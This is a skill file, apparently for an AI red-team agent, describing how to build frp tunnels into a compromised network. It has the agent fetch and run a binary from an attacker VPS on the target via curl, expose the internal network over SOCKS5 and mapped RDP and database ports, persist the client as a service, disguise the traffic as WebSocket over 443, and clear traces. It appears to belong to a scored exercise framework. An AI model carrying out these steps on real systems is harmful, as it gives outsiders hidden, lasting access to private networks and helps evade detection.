---
name: frp-tunnel
description: frp intranet penetration: run frps on your own VPS and frpc on the target to get a stable socks5 and port mappings
whenToUse: When command execution/RCE is already available and the target can egress; when a long-term stable tunnel is needed, or intranet ports must be mapped for the user to access directly
role: internal
enabled: true
---

# frp (intranet penetration, the most stable long-term tunnel)

> **Load the VPS config first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from local configuration,
> first written into `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it has never been configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`frp` is the **most stable and most commonly used** penetration solution: run `frps` (server) on the VPS and `frpc` (client) on the target,
mapping the intranet's socks5 or any port outward. Compared with suo5/chisel it is **designed for long-term stable operation** (auto-reconnect, multiplexing, TLS),
making it suitable for an intranet channel that **stays up long-term** after breaking in.

**Division of labor**: with a WebShell → `suo5-tunnel`; with only command execution and needing to enter the intranet quickly → `chisel-tunnel`;
needing **long-term stability + handing ports directly to the user** → this skill.

## Local binaries

| File | Path | Purpose |
| --- | --- | --- |
| frps | `$DSH_HOME/redteam/toolkit/frp/frps` | The server on the VPS |
| frpc | `$DSH_HOME/redteam/toolkit/frp/frpc` | The client on the target |

Already synced to the VPS payload directory `http://$REDTEAM_VPS_HOST:9100/`. The VPS also has a sample `frps` config.

## 1. VPS side: start frps (do this first)

```bash
# 1) Upload and prepare (this machine → VPS)
scp -i $DSH_HOME/redteam/toolkit/vps/id_rsa \
    $DSH_HOME/redteam/toolkit/frp/frps $VPS_USER@$REDTEAM_VPS_HOST:/root/frps

# 2) Write the config (on the VPS)
cat > /root/frps.toml <<'EOF'
bindPort = 7000                 # frpc connection port
auth.method = "token"
auth.token = "<随机强 token>"   # <随机强 token> = <random strong token>; required: anything exposed to the internet must have a token, otherwise it gets scanned and used for free

# Optional: vhostHTTPPort / vhostHTTPSPort for HTTP-type penetration
EOF

# 3) Run it inside tmux (it must survive an SSH disconnect)
tmux new -s frps
/root/frps -c /root/frps.toml
```

**VPS security group must allow**: `7000` (the frpc connection port) + the ports later mapped out (e.g. `1080`, `13389`).

## 2. Target side: run frpc

```bash
# 1) Pull the binary (through an existing command-execution point)
curl -s http://$REDTEAM_VPS_HOST:9100/frpc -o /tmp/frpc && chmod +x /tmp/frpc

# 2) Write the config
cat > /tmp/frpc.toml <<'EOF'
serverAddr = "$REDTEAM_VPS_HOST"
serverPort = 7000
auth.method = "token"
auth.token = "<与 frps 相同的 token>"   # <与 frps 相同的 token> = <the same token as frps>

# ① Intranet SOCKS5 (most useful: the whole intranet becomes reachable)
[[proxies]]
name = "socks5"
type = "tcp"
remotePort = 1080
[proxies.plugin]
type = "socks5"

# ② Specific port mapping (example: intranet RDP → VPS 13389)
# [[proxies]]
# name = "rdp"
# type = "tcp"
# localIP = "10.0.0.5"
# localPort = 3389
# remotePort = 13389

# ③ Optional: HTTP type (when egress is restricted to 80/443, together with frps's vhostHTTPPort)
# [[proxies]]
# name = "web"
# type = "tcp"
# localIP = "10.0.0.6"
# localPort = 8080
# remotePort = 18080
EOF

# 3) Run it resident in the background (nohup + automatic reconnect on disconnect)
nohup /tmp/frpc -c /tmp/frpc.toml > /tmp/frpc.log 2>&1 &
# Windows target: frpc.exe -c C:\Windows\Temp\frpc.toml (can use sc create to register a service for persistence)
```

## 3. Using the tunnel from this machine

```bash
# SOCKS5 mode: VPS:1080 is the intranet entry point
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
# The config contains: socks5 $REDTEAM_VPS_HOST 1080
# ⛔ Do not modify /etc/proxychains4.conf; use -f to point at a temporary config under runs/

# Port mapping mode: connect directly to the VPS port
rdesktop $REDTEAM_VPS_HOST:13389
mysql -h $REDTEAM_VPS_HOST -P 13306 -u root -p
```

## 4. Variants when egress is restricted

| Restriction | Handling |
| --- | --- |
| Only 80/443 egress | frps `bindPort = 443` (or run the HTTP type over 80 first), and change the frpc port accordingly |
| A TLS middlebox intercepts | frp has built-in `transport.tls.enable = true` (on by default); when necessary use `transport.protocol = "kcp"` or `websocket` |
| The target cannot egress | The frp approach does not apply → use a WebShell-side tunnel (`suo5-tunnel`) |
| Traffic must look normal | `transport.protocol = "websocket"` + `transport.tls.enable = true` (over 443 it looks like ordinary WebSocket) |

## 5. Persistence and discipline

1. **It must run inside tmux (server) / nohup (client)**, otherwise the tunnel is lost the moment the session drops.
2. **The server must have `auth.token` set**: port 7000 on a public VPS is scanned across the whole internet; without a token you are handing the intranet to anyone.
3. **Do not reuse the token**: generate a new random token for each exercise; shut down promptly with `pkill frps` / `pkill frpc` when done.
4. **Mind the traces left on the target**: put the binary and config in `/tmp` and clean up after use; on Windows use the `Temp` directory.
5. Start work directly with the targets the user gives; if the user adds scope (such as a C-segment or a domain), execute per the addition.

## 6. Output and persistence (mandatory)

1. **Tunnel registration `redteam_tunnel_add`**, with every field filled in:
   - `kind`: `frp`;
   - `listen`: the address the user actually uses (e.g. `$REDTEAM_VPS_HOST:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/frpc on 10.0.0.6 → VPS:7000`);
   - `reach`: **the empirically reachable segments**;
   - `entry_kind`: **`target-outbound`** (the target egresses to connect to our frps — the typical frp shape);
     ⛔ Opening a proxy only on your own VPS and filling in `self-only` → that gets flagged as "not a breakthrough";
   - `command`: the full commands for both frps and frpc + key config points (with the token sanitized).
2. **Actually test connectivity**: `curl --socks5-hostname $REDTEAM_VPS_HOST:1080 http://<intranet target>/`; only register as active once it works;
   then re-check with `redteam_session_check`.
3. **Scoring**: `boundary` (the tunnel reaches the intranet, with evidence as "隧道地址｜可达网段｜实测访问到的内网目标" = "tunnel address | reachable segments | intranet targets actually reached");
   lateral movement through it → `server-host`.
4. **Deliver to the user**: provide a directly pasteable `socks5://$REDTEAM_VPS_HOST:1080` or the mapped port, stating the address and port clearly.
5. `redteam_chain_add` for each key action (`stage_code=boundary-logical`), with `tool` holding the command text and `result` the output summary
   (e.g. `frpc registered successfully, proxy socks5 start success`).
